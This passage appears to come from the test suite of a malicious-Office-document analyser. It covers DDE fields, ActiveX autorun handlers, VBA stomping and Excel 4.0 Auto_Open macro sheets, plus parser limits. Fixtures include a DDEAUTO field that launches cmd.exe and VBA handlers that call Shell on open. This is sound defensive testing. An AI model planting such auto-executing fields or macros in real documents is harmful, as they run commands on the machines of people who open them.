    storage = _vba_storage({"Module1": (_SHELL_ONLY, "procedural")})
    directory, _ = vba_module.decompress(storage["dir"], 1 << 20)
    assert [m["name"] for m in vba_module.parse_dir(directory)["modules"]] == [b"Module1"]


def test_an_unknown_code_page_falls_back_rather_than_failing():
    assert vba_module._codec(31337) == "latin-1"
    assert vba_module._codec(65001) == "utf-8"
    assert vba_module._codec(1251) == "cp1251"


def test_the_source_agrees_with_olevba(write):
    """`oletools` is the reference and not a dependency."""
    olevba = pytest.importorskip("oletools.olevba")
    modules = {"ThisDocument": (_DROPPER, "document"), "Module1": (_SHELL_ONLY * 40, "procedural")}
    path = write("letter.doc", _cfb(_macro_doc(modules))[0])
    ours = {m["name"]: m["sha256"] for m in _vba(analyse(path))["modules"]}
    parser = olevba.VBA_Parser(str(path))
    theirs = {stream.rsplit("/", 1)[-1]: hashlib.sha256(code.encode("cp1252")).hexdigest()
              for _, stream, _, code in parser.extract_macros()}
    parser.close()
    assert ours == theirs


# ActiveX triggers: a control's handler runs when the control is drawn

def _document_module(body):
    return {"ThisDocument": ('Attribute VB_Name = "ThisDocument"\r\n' + body, "document")}


@pytest.mark.parametrize("handler, event", [
    ("InkPicture1_Painted", "ActiveX Painted"),
    ("Frame1_Layout", "ActiveX Layout"),
    ("MultiPage1_Layout", "ActiveX Layout"),
    ("TextBox1_GotFocus", "ActiveX GotFocus"),
    ("WebBrowser1_NavigateComplete2", "ActiveX NavigateComplete2"),
])
def test_a_control_handler_that_runs_on_open_is_a_trigger(write, handler, event):
    report = _macro_report(write, _document_module(
        f"Private Sub {handler}()\r\n  Shell \"x\"\r\nEnd Sub\r\n"))
    assert _vba(report)["auto_exec"] == [event]
    assert "vba_autorun_execution" in _vba_findings(report)


def test_a_control_trigger_is_reported_without_the_controls_name(write):
    """The control's name is the sample's choice, so it stays in the sample,
    like the source around it."""
    report = _macro_report(write, _document_module(
        "Private Sub Payload_Marker_8812_Painted()\r\nEnd Sub\r\n"))
    text = json.dumps({"data": report.data, "findings": report.findings}, default=str)

    assert _vba(report)["auto_exec"] == ["ActiveX Painted"]
    assert "Marker_8812" not in text


def test_events_a_person_causes_are_not_triggers(write):
    """A form with a button is a form. `Click` and `Change` need somebody."""
    report = _macro_report(write, _document_module(
        "Private Sub CommandButton1_Click()\r\nEnd Sub\r\n"
        "Private Sub TextBox1_Change()\r\nEnd Sub\r\n"
        "Private Sub ListBox1_MouseMove()\r\nEnd Sub\r\n"))
    assert _vba(report)["auto_exec"] == []


def test_a_control_handler_counts_only_in_a_document_module(write):
    """Controls on a document raise events in that document's module. In an
    ordinary module the same name is a procedure with an underscore."""
    source = 'Attribute VB_Name = "Module1"\r\nSub Frame1_Layout()\r\nEnd Sub\r\n'
    report = _macro_report(write, {"Module1": (source, "procedural")})
    assert _vba(report)["auto_exec"] == []


def test_a_user_form_resizing_is_not_a_control(write):
    """`UserForm_Resize` runs when a form is shown, and showing a form takes
    a macro that is already running."""
    report = _macro_report(write, _document_module(
        "Private Sub UserForm_Resize()\r\nEnd Sub\r\n"))
    assert _vba(report)["auto_exec"] == []



# What ran and came back short, counted by the corpus as the envelope does

def _short_report(notes, source="ole"):
    report = _corpus_report({})
    report.data[source] = {"parse_errors": list(notes)}
    return report


def test_the_corpus_counts_analysis_that_came_back_short():
    """The envelope has said `incomplete` for a parser that stopped early
    since v0.5.15. The corpus counted only parsers that never ran, so a run
    over real `.doc` files could not say whether the new reader read them."""
    result = corpus_module.CorpusResult()
    corpus_module._record(result, "benign", _short_report(["directory: the chain loops"]), False)
    corpus_module._record(result, "benign", _corpus_report({}), False)

    assert result.partial == {"ole": 1}
    assert result.incomplete == {}
    assert result.to_dict()["partial"] == {"ole": 1}
    assert "came back short: ole on 1 file(s)" in corpus_module.render(result)


def test_a_file_is_short_once_however_many_notes_it_left():
    result = corpus_module.CorpusResult()
    corpus_module._record(result, "benign", _short_report(
        ["stream 'a': claims 9 bytes", "stream 'b': claims 9 bytes", "budget: spent"]), False)
    assert result.partial == {"ole": 1}


def test_warnings_count_as_coming_back_short():
    report = _corpus_report({})
    report.data["pe"] = {"warnings": ["section table runs past the file"]}
    result = corpus_module.CorpusResult()
    corpus_module._record(result, "benign", report, False)
    assert result.partial == {"pe": 1}


def test_a_member_that_came_back_short_is_counted():
    parent = _corpus_report({})
    parent.children.append(_short_report(["dir: record runs past the end"]))
    result = corpus_module.CorpusResult()
    corpus_module._record(result, "benign", parent, False)
    assert result.partial == {"ole": 1}


def test_a_clean_corpus_says_nothing_came_back_short(tmp_path):
    benign = tmp_path / "benign"
    benign.mkdir()
    (benign / "a.doc").write_bytes(_word_doc([("an ordinary letter", True)]))
    result = corpus_module.scan_corpus(tmp_path)

    assert result.to_dict()["partial"] == {}
    assert "came back short" not in corpus_module.render(result)


def test_a_damaged_compound_file_in_a_corpus_is_counted(tmp_path):
    benign = tmp_path / "benign"
    benign.mkdir()
    blob, layout = _cfb({"WordDocument": b"w" * 5000})
    blob = _set_fat(blob, layout, layout["entries"]["WordDocument"][1], 0x00FFFFFF)
    (benign / "a.doc").write_bytes(blob)
    result = corpus_module.scan_corpus(tmp_path)

    # The filler is one 5000 byte run, which the strings extractor also
    # reports cutting short: that is its own true statement.
    assert result.partial["ole"] == 1


# Word 97-2003 text and the DDE fields in it
#
# Every real .doc in the oletools test set holds its text in one piece, so
# the fixtures here split it: pieces in both encodings, stored out of order,
# a field spread across two of them. Checked against msodde on the real
# Office 2003, 2013 and 2016 files during development.

def _word_doc(pieces, table="1Table", decoy=None, flags=0, prc=b"", extra=None):
    """A compound file whose WordDocument text is `pieces` in reading order.

    Each piece is (text, compressed). They are written to the stream in
    reverse, so a reader that walks the stream front to back reads the
    document backwards.
    """
    header_size = 1024
    body = bytearray()
    placed = []
    for text, compressed in reversed(pieces):
        start = header_size + len(body)
        encoded = text.encode("cp1252") if compressed else text.encode("utf-16-le")
        body += encoded
        placed.append((start, compressed))
    placed.reverse()
    cps, cp = [0], 0
    for text, _ in pieces:
        cp += len(text)
        cps.append(cp)
    pcds = b"".join(struct.pack("<HIH", 0, (start * 2) | 0x40000000 if compressed else start, 0)
                    for start, compressed in placed)
    plc = struct.pack(f"<{len(cps)}I", *cps) + pcds
    clx = prc + b"\x02" + struct.pack("<I", len(plc)) + plc
    fib = bytearray(header_size)
    struct.pack_into("<HH", fib, 0, 0xA5EC, 0x00C1)
    struct.pack_into("<H", fib, 0x0A, flags | (0x0200 if table == "1Table" else 0))
    struct.pack_into("<H", fib, 32, 14)
    struct.pack_into("<H", fib, 34 + 28, 22)
    blob = 34 + 28 + 2 + 88
    struct.pack_into("<H", fib, blob, 93)
    struct.pack_into("<II", fib, blob + 2 + 33 * 8, 0, len(clx))
    tree = {"WordDocument": bytes(fib) + bytes(body), table: clx}
    if decoy is not None:
        tree["0Table" if table == "1Table" else "1Table"] = decoy
    tree.update(extra or {})
    return _cfb(tree)[0]


def _doc(report):
    return report.data["ole"]["doc"]


_DOC_DDE = '\x13 DDEAUTO c:\\\\windows\\\\system32\\\\cmd.exe "/k marker_5521" \x14x\x15'


def test_a_dde_field_in_a_doc_is_found(write):
    report = analyse(write("letter.doc", _word_doc([("Dear reader. " + _DOC_DDE, True)])))
    finding = _ole_findings(report)["ole_dde_command"]

    assert finding["severity"] == "medium"
    assert finding["discriminator"] == "DDEAUTO"
    assert "cmd" in finding["detail"]
    assert at_gate(report, "medium")


def test_the_text_of_a_doc_never_reaches_the_report(write):
    report = analyse(write("letter.doc", _word_doc([("private_words_8820 " + _DOC_DDE, True)])))
    text = json.dumps({"data": report.data, "findings": report.findings}, default=str)

    assert "private_words_8820" not in text
    assert "marker_5521" not in text
    assert _doc(report)["text_chars"] > 0


def test_pieces_are_read_in_reading_order_and_either_encoding(write):
    """A field split across a one-byte piece and a UTF-16 piece, stored in
    the stream in the opposite order, is one field."""
    first, second = _DOC_DDE[:9], _DOC_DDE[9:]
    report = analyse(write("split.doc", _word_doc([("intro " + first, True), (second, False)])))

    assert _doc(report)["pieces"] == 2
    assert _doc(report)["text_chars"] == len("intro " + _DOC_DDE)
    assert "ole_dde_command" in _ole_findings(report)


def test_the_live_table_stream_is_the_one_the_header_names(write):
    """The other table stream is what the last save left behind."""
    blob = _word_doc([("plain text with no fields", True)], table="0Table",
                     decoy=b"\x02" + struct.pack("<I", 0))
    report = analyse(write("table.doc", blob))
    assert report.data["ole"]["parse_errors"] == []
    assert _doc(report)["text_chars"] == len("plain text with no fields")


def test_property_runs_before_the_piece_table_are_skipped(write):
    prc = b"\x01" + struct.pack("<h", 6) + b"\x00" * 6
    report = analyse(write("prc.doc", _word_doc([(_DOC_DDE, True)], prc=prc)))
    assert "ole_dde_command" in _ole_findings(report)


def test_a_dde_field_in_a_doc_named_by_a_quote_field_is_found(write):
    codes = " ".join(str(ord(c)) for c in "DDEAUTO")
    # No cached result on the inner field, so only evaluating it finds this.
    text = f'\x13\x13 QUOTE {codes} \x14\x15 cmd "/c x"\x14r\x15'
    assert "ole_dde_command" in _ole_findings(analyse(write("q.doc", _word_doc([(text, True)]))))


def test_a_doc_field_result_is_not_an_instruction(write):
    text = '\x13 PAGE \x14DDEAUTO cmd /c x\x15 and DDEAUTO cmd typed in a paragraph'
    report = analyse(write("result.doc", _word_doc([(text, True)])))
    assert not {"ole_dde", "ole_dde_command"} & set(_ole_findings(report))


def test_a_doc_dde_field_linking_a_workbook_is_low(write):
    text = '\x13 DDE Excel "C:\\\\q\\\\sales.xlsx" R1C1 \x144\x15'
    finding = _ole_findings(analyse(write("link.doc", _word_doc([(text, True)]))))["ole_dde"]
    assert finding["severity"] == "low"


@pytest.mark.parametrize("flag", [0x0100, 0x8000])
def test_an_encrypted_or_obfuscated_doc_says_so(write, flag):
    report = analyse(write("locked.doc", _word_doc([(_DOC_DDE, True)], flags=flag)))

    assert "ole_encrypted" in _ole_findings(report)
    assert "ole_dde_command" not in _ole_findings(report)
    assert any("encrypted" in note for note in report.thin().values())


def test_a_piece_pointing_past_the_stream_is_said(write):
    blob = bytearray(_word_doc([("some text", True)]))
    data = ole_module.describe(bytes(blob))
    assert data["parse_errors"] == []
    # Point the one piece far past the end of WordDocument.
    plc_at = bytes(blob).index(b"\x02" + struct.pack("<I", 16)) + 5
    struct.pack_into("<I", blob, plc_at + 8 + 2, 0x3FFFFFF0 | 0x40000000)
    data = ole_module.describe(bytes(blob))
    assert any("points past the WordDocument stream" in n for n in data["parse_errors"])


def test_a_missing_table_stream_is_said(write):
    blob = _word_doc([("text", True)], table="1Table")
    tree_blob = blob.replace("1Table".encode("utf-16-le"), "9Table".encode("utf-16-le"))
    data = ole_module.describe(tree_blob)
    assert any("1Table stream the header names is missing" in n for n in data["parse_errors"])


def test_a_word_stream_without_a_word_header_is_said(write):
    data = ole_module.describe(_cfb({"WordDocument": b"\x00" * 600})[0])
    assert any("no Word header" in n for n in data["parse_errors"])


def test_the_doc_piece_count_is_capped(write):
    blob = _word_doc([(f"p{n} ", True) for n in range(20)])
    data = ole_module.describe(blob, {**DEFAULT_CONFIG, "doc_max_pieces": 5})

    assert data["doc"]["pieces"] == 5
    assert data["doc"]["truncated"] is True


def test_the_doc_text_is_capped(write):
    blob = _word_doc([("x" * 5000, True), (_DOC_DDE, True)])
    data = ole_module.describe(blob, {**DEFAULT_CONFIG, "doc_max_text_chars": 1000})

    assert data["doc"]["text_chars"] == 1000
    assert any("past 1000 characters" in n for n in data["parse_errors"])


def test_a_flood_of_open_fields_is_bounded():
    """Sixteen million characters inside unclosed fields is a file anybody
    can make. Appending a character at a time would be quadratic, and every
    open field holds a stack entry."""
    started = time.perf_counter()
    tracemalloc.start()
    found, notes = msdoc_module.fields("\x13" * 500_000 + "x" * 4_000_000)
    peak = tracemalloc.get_traced_memory()[1]
    tracemalloc.stop()

    assert found == []
    assert any("nested deeper than 64" in n for n in notes)
    assert peak < 64 * 1048576
    assert time.perf_counter() - started < 20


def test_a_harmless_doc_says_nothing_about_fields(write):
    report = analyse(write("plain.doc", _word_doc([("\x13 PAGE \x143\x15 an ordinary letter", True)])))

    assert _doc(report)["dde"] == []
    assert not {"ole_dde", "ole_dde_command"} & set(_ole_findings(report))


def test_a_little_extra_fat_is_not_a_problem(write):
    """Office and the encryption tools allocate a FAT sector more than a file
    uses. The first version of the note fired on every encrypted document in
    the oletools test set."""
    blob = bytearray(_cfb({"WordDocument": b"w" * 5000})[0])
    # As many FAT sectors as the file has sectors: wasteful, and possible.
    struct.pack_into("<I", blob, 44, ole_module.CompoundFile(bytes(blob), 8192).sector_count)
    data = ole_module.describe(bytes(blob))
    assert not any("FAT sectors" in n for n in data["parse_errors"])


def test_the_doc_reader_agrees_with_msodde(write):
    """`oletools` is the reference and not a dependency.

    Only where both should see the field. msodde reads the `WordDocument`
    bytes as they lie, so a field split across a one-byte piece and a UTF-16
    piece is invisible to it; following the piece table is what finds that
    one, and `test_pieces_are_read_in_reading_order_and_either_encoding`
    holds it.
    """
    msodde = pytest.importorskip("oletools.msodde")
    path = write("letter.doc", _word_doc([("intro " + _DOC_DDE, True)]))
    assert "DDEAUTO" in msodde.process_file(str(path))
    assert [f["field"] for f in _doc(analyse(path))["dde"]] == ["DDEAUTO"]

    split = write("split.doc", _word_doc([("intro " + _DOC_DDE[:9], True), (_DOC_DDE[9:], False)]))
    assert msodde.process_file(str(split)) == ""
    assert [f["field"] for f in _doc(analyse(split))["dde"]] == ["DDEAUTO"]



# VBA stomping: compiled code that is not the source shown
#
# Office stores each module twice, as p-code and as source, and runs the
# p-code when the version matches. A stomped document replaces the source
# after compiling. The p-code's line table says how many lines were compiled;
# on every real Office module measured it matched the source exactly.

def _pcode(lines, big_endian=False, bodies=None, header=b""):
    """Module p-code with just enough structure: the line table pcodedmp
    documents, at 0x3C past the dword at 0x19, opening with 0xCAFE, then one
    12-byte entry per line (length at +4, offset at +8) and the line bodies.
    `header` is printable bait placed outside every line."""
    endian = ">" if big_endian else "<"
    bodies = list(bodies or []) + [b""] * (lines - len(bodies or []))
    table = 0x3C
    start = table + 6 + 12 * lines + 10
    buf = bytearray(start)
    buf[3] = 1 if big_endian else 0
    struct.pack_into(f"{endian}I", buf, 0x19, 0)
    buf[0x1D:0x1D + len(header)] = header
    struct.pack_into(f"{endian}H", buf, table, 0xCAFE)
    struct.pack_into(f"{endian}H", buf, table + 4, lines)
    offset, blob = 0, b""
    for index, body in enumerate(bodies):
        struct.pack_into(f"{endian}HI", buf, table + 6 + index * 12 + 4, len(body), 0)
        struct.pack_into(f"{endian}I", buf, table + 6 + index * 12 + 8, offset)
        blob += body
        offset += len(body)
    return bytes(buf) + blob + b"\x00" * 32


def _literal(text, big_endian=False):
    """An opcode word, a length, the string, padded to even."""
    endian = ">" if big_endian else "<"
    raw = text.encode("ascii")
    return struct.pack(f"{endian}HH", 0, len(raw)) + raw + (b"\x00" if len(raw) % 2 else b"")


_HONEST = ('Attribute VB_Name = "Module1"\r\nSub Report()\r\n'
           '    MsgBox "done"\r\nEnd Sub\r\n')


def _stomp_report(write, source, lines, version=0xAF, **kwargs):
    return _macro_report(write, {"Module1": (source, "procedural")},
                         pcode=_pcode(lines, **kwargs), version=version)


# v0.7.0: what the compiled lines say, not only how many there are

def test_compiled_literals_matching_the_source_are_not_stomping(write):
    report = _stomp_report(write, _HONEST, 3, bodies=[b"", _literal("done")])
    module = _vba(report)["modules"][0]

    assert module["pcode_literals"] == 1
    assert module["stomped"] is None


def test_a_decoy_with_the_same_line_count_and_other_strings_is_stomping(write):
    """The case v0.6.3 named and could not see: as many lines as the code it
    replaced, so the count matches, and a different string in it."""
    report = _stomp_report(write, _HONEST, 3,
                           # Not a URL: the strings extractor reports URLs
                           # anywhere in a file by design, and this checks
                           # that the p-code reader adds nothing of its own.
                           bodies=[b"", _literal("payload marker 6614 text")])
    finding = _vba_findings(report)["vba_stomped"]

    assert "literals differ" in finding["detail"]
    assert "payload marker 6614" not in json.dumps(report.to_dict(), default=str)


def test_a_literal_with_quotes_matches_its_doubled_form(write):
    """VBA writes a quote inside a string as two."""
    source = ('Attribute VB_Name = "Module1"\r\nSub Report()\r\n'
              '    MsgBox "say ""hi"" now"\r\nEnd Sub\r\n')
    report = _stomp_report(write, source, 3, bodies=[b"", _literal('say "hi" now')])
    assert _vba(report)["modules"][0]["stomped"] is None


def test_short_and_unprintable_runs_are_not_literals():
    pcode = _pcode(2, bodies=[_literal("abc"), struct.pack("<HH", 0, 5) + b"\x01\x02ab\x03\x00"])
    assert vba_module.pcode_literals(pcode, 0xAF) == []


def test_printable_bytes_outside_every_line_are_not_literals():
    """The module header holds structures that look like text; measured on
    real p-code, every run found there was noise. Only lines are read."""
    pcode = _pcode(1, header=struct.pack("<H", 8) + b"Office__")
    assert vba_module.pcode_literals(pcode, 0xAF) == []


def test_big_endian_literals_are_read():
    pcode = _pcode(1, big_endian=True, bodies=[_literal("Hello there", big_endian=True)])
    assert vba_module.pcode_literals(pcode, 0xAF) == ["Hello there"]


def test_a_line_entry_pointing_outside_the_p_code_is_harmless():
    pcode = bytearray(_pcode(2, bodies=[_literal("first one"), _literal("second")]))
    struct.pack_into("<I", pcode, 0x3C + 6 + 12 + 8, 0x7FFFFFF0)
    assert vba_module.pcode_literals(bytes(pcode), 0xAF) == ["first one"]


def test_literals_are_not_read_where_the_p_code_does_not_run():
    pcode = _pcode(1, bodies=[_literal("anything")])
    assert vba_module.pcode_literals(pcode, 0xFFFF) is None
    assert vba_module.pcode_literals(pcode, 0x5E) is None


def test_the_literal_list_is_capped(monkeypatch):
    monkeypatch.setattr(vba_module, "_LITERALS_KEPT", 3)
    pcode = _pcode(1, bodies=[b"".join(_literal(f"text{n:02d}") for n in range(10))])
    assert len(vba_module.pcode_literals(pcode, 0xAF)) == 3


def test_compiled_code_matching_its_source_is_not_stomped(write):
    report = _stomp_report(write, _HONEST, 3)
    module = _vba(report)["modules"][0]

    assert module["pcode_lines"] == 3
    assert module["stomped"] is None
    assert "vba_stomped" not in _vba_findings(report)


def test_a_decoy_source_is_stomping_and_reaches_the_gate_alone(write):
    """The decoy is harmless by design, so nothing that reads the source
    finds anything. That is the point of the technique, and why this key is
    at the gate on its own."""
    report = _stomp_report(write, _HONEST, 40)
    finding = _vba_findings(report)["vba_stomped"]

    assert finding["severity"] == "medium"
    assert "line count differs" in finding["detail"]
    assert "Module1" not in finding["detail"]
    assert set(_vba_findings(report)) == {"vba_stomped"}
    assert at_gate(report, "medium")


def test_compiled_code_with_its_source_removed_is_stomping(write):
    report = _stomp_report(write, 'Attribute VB_Name = "Module1"\r\n', 12)
    assert _vba(report)["modules"][0]["stomped"] == "source missing"


def test_a_project_marked_for_recompiling_is_not_judged(write):
    """Version 0xFFFF tells Office to compile from source, so the p-code
    never runs and cannot be what was hidden."""
    report = _stomp_report(write, _HONEST, 40, version=0xFFFF)
    assert _vba(report)["modules"][0]["pcode_lines"] is None
    assert "vba_stomped" not in _vba_findings(report)


def test_a_vba5_project_is_not_judged(write):
    report = _stomp_report(write, _HONEST, 40, version=0x5E)
    assert _vba(report)["modules"][0]["pcode_lines"] is None


def test_p_code_without_a_line_table_is_not_judged(write):
    report = _macro_report(write, {"Module1": (_HONEST, "procedural")}, version=0xAF)
    assert _vba(report)["modules"][0]["pcode_lines"] is None


def test_a_module_compiled_to_no_lines_is_not_stomping(write):
    """Office leaves a module uncompiled until it is needed, so source with
    an empty line table is ordinary. Code with nothing shown is the
    technique, not the reverse."""
    assert _vba(_stomp_report(write, _HONEST, 0))["modules"][0]["stomped"] is None


def test_continued_lines_are_counted_either_way(write):
    """Whether `_` continuations are one p-code line or several is not
    documented, so both counts are honest."""
    source = ('Attribute VB_Name = "Module1"\r\nSub Report()\r\n'
              '    x = 1 + _\r\n        2\r\nEnd Sub\r\n')
    for lines in (3, 4):
        assert _vba(_stomp_report(write, source, lines))["modules"][0]["stomped"] is None
    assert _vba(_stomp_report(write, source, 9))["modules"][0]["stomped"] == "line count differs"


def test_trailing_blank_lines_are_counted_either_way(write):
    source = _HONEST + "\r\n\r\n"
    for lines in (3, 5):
        assert _vba(_stomp_report(write, source, lines))["modules"][0]["stomped"] is None


def test_big_endian_p_code_is_read(write):
    """A project saved on a Mac stores its p-code big-endian."""
    report = _stomp_report(write, _HONEST, 40, big_endian=True)
    assert _vba(report)["modules"][0]["pcode_lines"] == 40


def test_a_source_cut_at_the_cap_is_not_called_stomped(write):
    """A cut source has fewer lines than it compiled to, for an honest reason."""
    source = 'Attribute VB_Name = "Module1"\r\n' + "x = 1\r\n" * 20000
    report = _macro_report(write, {"Module1": (source, "procedural")},
                           pcode=_pcode(20000), version=0xAF,
                           config={**DEFAULT_CONFIG, "vba_max_module_bytes": 4096})
    assert _vba(report)["modules"][0]["stomped"] is None


def test_the_project_version_is_read_only_from_a_real_header():
    assert vba_module.project_version(struct.pack("<HHBH", 0x61CC, 0xAF, 0, 0)) == 0xAF
    assert vba_module.project_version(b"\x00\x00\xaf\x00") is None
    assert vba_module.project_version(None) is None


def test_p_code_whose_table_lacks_the_magic_is_not_judged(write):
    report = _macro_report(write, {"Module1": (_HONEST, "procedural")},
                           pcode=b"\x00" * 200, version=0xAF)
    assert _vba(report)["modules"][0]["pcode_lines"] is None


def test_the_header_attributes_are_not_lines_of_code(write):
    """`Attribute VB_Name` and its neighbours are hidden in the editor and not
    compiled. Counting them would let a decoy pad its way to a match."""
    source = ('Attribute VB_Name = "Module1"\r\nAttribute VB_Base = "x"\r\n'
              'Attribute VB_Creatable = False\r\n' + _HONEST.split("\r\n", 1)[1])
    assert _vba(_stomp_report(write, source, 6))["modules"][0]["stomped"] == "line count differs"


# Excel 4.0 macros: macro sheets, and Auto_Open
#
# The same workbook can be saved three ways, BIFF records in a .xls, XML in
# a .xlsm, BIFF12 in a .xlsb, and must say the same thing in each. Checked
# during development against the oletools Excel 4 samples in six formats,
# three of which olevba does not report.

def _biff_record(kind, body=b""):
    return struct.pack("<HH", kind, len(body)) + body


def _biff_name(name=None, builtin=None, biff8=True):
    if builtin is not None:
        flags, text = 0x0020, bytes([builtin])
    else:
        flags, text = 0, name.encode("latin-1")
    head = struct.pack("<HBBHHHBBBB", flags, 0, len(text), 0, 0, 0, 0, 0, 0, 0)
    return _biff_record(0x0018, head + (b"\x00" if biff8 else b"") + text)


def _workbook_stream(sheets, names=(), biff8=True, filepass=False):
    """`sheets` is a list of (state, sheet_type, bof_type)."""
    version = 0x0600 if biff8 else 0x0500
    bof = lambda kind: _biff_record(0x0809, struct.pack("<HH", version, kind) + b"\x00" * 12)
    head = bof(0x0005) + (_biff_record(0x002F, b"\x00" * 6) if filepass else b"")
    tables = [lambda offset, s=s: _biff_record(0x0085, struct.pack("<IBB", offset, s[0], s[1])
                                                + b"\x05\x00Sheet") for s in sheets]
    table_size = sum(len(t(0)) for t in tables)
    name_bytes = b"".join(names)
    globals_size = len(head) + table_size + len(name_bytes) + 4
    bodies, offsets, cursor = [], [], globals_size
    for _, _, bof_type in sheets:
        body = bof(bof_type) + _biff_record(0x000A)
        offsets.append(cursor)
        bodies.append(body)
        cursor += len(body)
    return (head + b"".join(t(o) for t, o in zip(tables, offsets)) + name_bytes
            + _biff_record(0x000A) + b"".join(bodies))


def _xls(write, sheets, names=(), name="book.xls", **kwargs):
    stream = "Workbook" if kwargs.get("biff8", True) else "Book"
    return analyse(write(name, _cfb({stream: _workbook_stream(sheets, names, **kwargs)})[0]))


_MACRO, _WORKSHEET = (0, 0x01, 0x0040), (0, 0x00, 0x0010)


def _xlm(report):
    def walk(node):
        yield node
        for child in node.children:
            yield from walk(child)
    return {f["key"]: f for node in walk(report) for f in node.findings
            if f["key"].startswith("xlm_")}


def test_a_macro_sheet_that_runs_on_open_reaches_the_gate(write):
    report = _xls(write, [_MACRO, _WORKSHEET], [_biff_name(builtin=0x01)])
    findings = _xlm(report)

    assert findings["xlm_auto_open"]["severity"] == "medium"
    assert findings["xlm_macro_sheet"]["severity"] == "low"
    assert at_gate(report, "medium")


def test_a_macro_sheet_alone_stays_low(write):
    """Old finance workbooks still carry them."""
    report = _xls(write, [_MACRO, _WORKSHEET])
    assert set(_xlm(report)) == {"xlm_macro_sheet"}
    assert not at_gate(report, "medium")


def test_auto_open_without_a_macro_sheet_is_nothing(write):
    assert _xlm(_xls(write, [_WORKSHEET], [_biff_name(builtin=0x01)])) == {}


def test_a_very_hidden_macro_sheet_says_so(write):
    report = _xls(write, [(2, 0x01, 0x0040), (1, 0x01, 0x0040)])
    detail = _xlm(report)["xlm_macro_sheet"]["detail"]

    assert "1 very hidden" in detail and "1 hidden" in detail


def test_a_sheet_whose_own_header_says_macro_is_a_macro_sheet(write):
    """The sheet table and the sheet's BOF are separate fields."""
    assert "xlm_macro_sheet" in _xlm(_xls(write, [(0, 0x00, 0x0040)]))


@pytest.mark.parametrize("name, runs", [
    ("Auto_Open", True), ("auto_open2", True), ("AUTO_OPENxyz", True),
    ("MyAuto_Open", False), ("Auto_Close", False),
])
def test_excel_runs_any_name_starting_auto_open(write, name, runs):
    report = _xls(write, [_MACRO], [_biff_name(name)])
    assert ("xlm_auto_open" in _xlm(report)) is runs


def test_an_excel_5_workbook_is_read(write):
    """BIFF5 has no encoding byte before a name, so it starts one earlier."""
    report = _xls(write, [_MACRO], [_biff_name(builtin=0x01, biff8=False)], biff8=False)
    assert "xlm_auto_open" in _xlm(report)


def test_an_encrypted_xls_says_so_and_judges_nothing_after(write):
    report = _xls(write, [_MACRO], [_biff_name(builtin=0x01)], filepass=True)

    assert "ole_encrypted" in _ole_findings(report)
    assert _xlm(report) == {}
    assert any("encrypted" in note for note in report.thin().values())


def test_the_workbook_globals_are_walked_a_bounded_number_of_records(write, monkeypatch):
    monkeypatch.setattr(xlm_module, "_MAX_RECORDS", 5)
    stream = _biff_record(0x0809, struct.pack("<HH", 0x0600, 5)) + _biff_record(0x0012, b"\x00\x00") * 50
    data = xlm_module.from_biff(stream)
    assert any("more than 5 records" in note for note in data["problems"])


_MACROSHEET_REL = "http://schemas.microsoft.com/office/2006/relationships/xlMacrosheet"
_SHEET_REL = "http://schemas.openxmlformats.org/officeDocument/2006/relationships/worksheet"


def _xlsm(sheets, names=(), workbook="xl/workbook.xml", prefix="r", binary=False):
    """`sheets` is a list of (state, macro). Saved as .xlsm, or as .xlsb."""
    rels, entries, records = [], [], b""
    for index, (state, macro) in enumerate(sheets, start=1):
        target = f"{'macrosheets' if macro else 'worksheets'}/sheet{index}.{'bin' if binary else 'xml'}"
        rels.append(f'<Relationship Id="rId{index}" Type="{_MACROSHEET_REL if macro else _SHEET_REL}" '
                    f'Target="{target}"/>')
        entries.append(f'<sheet name="S{index}" sheetId="{index}" {prefix}:id="rId{index}"'
                       + (f' state="{state}"' if state != "visible" else "") + "/>")
        rid = f"rId{index}".encode("utf-16-le")
        sheet_name = f"S{index}".encode("utf-16-le")
        code = {"visible": 0, "hidden": 1, "veryHidden": 2}[state]
        records += _brt(0x009C, struct.pack("<II", code, index) + struct.pack("<I", len(rid) // 2)
                        + rid + struct.pack("<I", len(sheet_name) // 2) + sheet_name)
    for name in names:
        encoded = name.encode("utf-16-le")
        records += _brt(0x0027, struct.pack("<IBI", 0x20, 0, 0xFFFFFFFF)
                        + struct.pack("<I", len(encoded) // 2) + encoded)
    folder, leaf = workbook.rsplit("/", 1)
    if binary:
        leaf = leaf.replace(".xml", ".bin")
        body = records
    else:
        defined = "".join(f'<definedName name="{n}">S1!$A$1</definedName>' for n in names)
        body = ('<?xml version="1.0"?><workbook xmlns="http://schemas.openxmlformats.org/'
                f'spreadsheetml/2006/main" xmlns:{prefix}="http://schemas.openxmlformats.org/'
                f'officeDocument/2006/relationships"><sheets>{"".join(entries)}</sheets>'
                + (f"<definedNames>{defined}</definedNames>" if names else "") + "</workbook>").encode()
    parts = [("[Content_Types].xml", b"<Types/>" + b" " * 100),
             (f"{folder}/{leaf}", body),
             (f"{folder}/_rels/{leaf}.rels",
              f'<Relationships>{"".join(rels)}</Relationships>'.encode())]
    parts += [(f"{folder}/{'macrosheets' if m else 'worksheets'}/sheet{i}.{'bin' if binary else 'xml'}",
               b"<xm:macrosheet>formula_marker_4410</xm:macrosheet>" + b" " * 80)
              for i, (_, m) in enumerate(sheets, start=1)]
    return _zip_bytes(parts)


def _brt(kind, body):
    def varint(value, width):
        out = bytearray()
        for _ in range(width):
            byte = value & 0x7F
            value >>= 7
            out.append(byte | (0x80 if value else 0))
            if not value:
                break
        return bytes(out)
    return varint(kind, 2) + varint(len(body), 4) + body


def test_an_xlsm_macro_sheet_that_runs_on_open_is_found(write):
    report = analyse(write("book.xlsm", _xlsm([("veryHidden", True), ("visible", False)],
                                               ["_xlnm.Auto_Open"])))
    findings = _xlm(report)

    assert findings["xlm_auto_open"]["severity"] == "medium"
    assert "1 very hidden" in findings["xlm_macro_sheet"]["detail"]


def test_an_xlsb_macro_sheet_that_runs_on_open_is_found(write):
    """BIFF12: a record type of 0x9C needs two bytes of its variable-length
    header, which is what this exercises."""
    report = analyse(write("book.xlsb", _xlsm([("veryHidden", True)], ["Auto_Open"], binary=True)))
    findings = _xlm(report)

    assert "xlm_auto_open" in findings
    assert "1 very hidden" in findings["xlm_macro_sheet"]["detail"]


def test_a_workbook_part_with_another_name_is_found(write):
    """OPC finds the workbook through its relationships."""
    report = analyse(write("book.xlsm", _xlsm([("visible", True)], ["_xlnm.Auto_Open"],
                                               workbook="data/main.xml")))
    assert "xlm_auto_open" in _xlm(report)


def test_the_relationship_prefix_is_the_authors_choice(write):
    report = analyse(write("book.xlsm", _xlsm([("veryHidden", True)], prefix="q")))
    assert "1 very hidden" in _xlm(report)["xlm_macro_sheet"]["detail"]


def test_a_workbook_says_the_same_thing_however_it_was_saved(write):
